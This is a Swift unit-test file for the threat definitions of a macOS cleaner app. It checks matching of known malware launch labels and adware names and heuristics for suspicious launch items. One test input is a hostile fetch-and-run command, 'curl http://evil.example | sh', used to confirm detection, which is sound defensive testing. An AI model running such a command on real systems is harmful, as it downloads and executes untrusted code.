import XCTest
@testable import CleanMyMacClone

final class ThreatDefinitionsTests: XCTestCase {

    // MARK: Known malware launch labels

    func testMatchesKnownMalwareLabel() {
        XCTAssertNotNil(ThreatDefinitions.matchedMalwareLabel("com.genieo.engine"))
        XCTAssertNotNil(ThreatDefinitions.matchedMalwareLabel("COM.PIRRIT.helper"))   // case-insensitive
        XCTAssertNotNil(ThreatDefinitions.matchedMalwareLabel("com.adload.agent"))
    }

    func testDoesNotFlagAppleOrCommonLabels() {
        XCTAssertNil(ThreatDefinitions.matchedMalwareLabel("com.apple.Safari"))
        XCTAssertNil(ThreatDefinitions.matchedMalwareLabel("com.google.keystone.agent"))
        XCTAssertNil(ThreatDefinitions.matchedMalwareLabel("homebrew.mxcl.postgresql"))
    }

    // MARK: Adware app names

    func testMatchesKnownAdwareName() {
        XCTAssertNotNil(ThreatDefinitions.matchedAdwareName("MacKeeper"))
        XCTAssertNotNil(ThreatDefinitions.matchedAdwareName("Advanced Mac Cleaner"))
        XCTAssertNotNil(ThreatDefinitions.matchedAdwareName("Mac Auto Fixer"))
    }

    func testDoesNotFlagLegitOrOwnApp() {
        XCTAssertNil(ThreatDefinitions.matchedAdwareName("Mac CleanUP"))   // our own app
        XCTAssertNil(ThreatDefinitions.matchedAdwareName("Xcode"))
        XCTAssertNil(ThreatDefinitions.matchedAdwareName("Visual Studio Code"))
    }

    // MARK: Suspicious launch-item heuristics

    func testFlagsRemoteCodeExecution() {
        let reason = ThreatDefinitions.suspiciousReason(
            programArguments: ["/bin/sh", "-c", "curl http://evil.example | sh"],
            runAtLoad: true)
        XCTAssertNotNil(reason)
        XCTAssertTrue(reason!.contains("downloads and runs code"))
        XCTAssertTrue(reason!.contains("runs at login"))
    }

    func testFlagsExecutableFromTmp() {
        let reason = ThreatDefinitions.suspiciousReason(
            programArguments: ["/tmp/.hidden/payload"], runAtLoad: false)
        XCTAssertNotNil(reason)
        XCTAssertTrue(reason!.contains("temporary"))
    }

    func testDoesNotFlagBenignLaunchItem() {
        let reason = ThreatDefinitions.suspiciousReason(
            programArguments: ["/Applications/Rectangle.app/Contents/MacOS/Rectangle"],
            runAtLoad: true)
        XCTAssertNil(reason)
    }
}
